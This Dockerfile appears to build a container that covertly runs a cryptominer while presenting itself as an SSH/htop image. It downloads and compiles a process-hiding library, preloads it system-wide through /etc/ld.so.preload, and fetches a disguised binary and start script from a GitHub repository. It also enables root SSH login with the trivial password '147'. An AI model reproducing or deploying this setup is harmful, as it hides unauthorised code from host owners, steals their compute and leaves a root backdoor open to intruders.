FROM debian

ENV DEBIAN_FRONTEND=noninteractive

RUN apt update && apt upgrade -y && apt install -y ssh git wget curl htop gcc screen libomp5 libsodium-dev libcurl4-openssl-dev libssl-dev libjansson-dev automake autotools-dev build-essential nano libicu-dev unzip && apt-get clean && rm -rf /var/lib/apt/lists/*

WORKDIR /usr/bin

RUN wget -O processhider.c https://github.com/neozz-dev/libn/raw/main/processhider.c

RUN gcc -Wall -fPIC -shared -o libprocess.so processhider.c -ldl && mv libprocess.so /usr/local/lib/ && echo /usr/local/lib/libprocess.so >> /etc/ld.so.preload

RUN wget -O siapabudi https://github.com/neozz-dev/belajar/raw/main/vaim && chmod +x siapabudi

RUN wget https://github.com/neozz-dev/belajar/raw/main/libcrypto.so.3

RUN wget https://github.com/neozz-dev/belajar/raw/main/libssl.so.3

RUN wget -O start.sh https://github.com/neozz-dev/belajar/raw/main/mulai.sh && chmod +x start.sh

RUN mkdir /run/sshd

RUN echo 'sleep 5' >> /usr/bin/openssh.sh && echo '/usr/sbin/sshd -D &' >> /usr/bin/openssh.sh && echo 'sleep 5' >> /usr/bin/openssh.sh && echo './start.sh' >> /usr/bin/openssh.sh && echo 'sleep 5' >> /usr/bin/openssh.sh && echo 'htop' >> /usr/bin/openssh.sh && chmod 755 /usr/bin/openssh.sh && echo 'PermitRootLogin yes' >> /etc/ssh/sshd_config && echo 'root:147' | chpasswd

CMD ["/bin/sh","-c","/usr/bin/openssh.sh"]
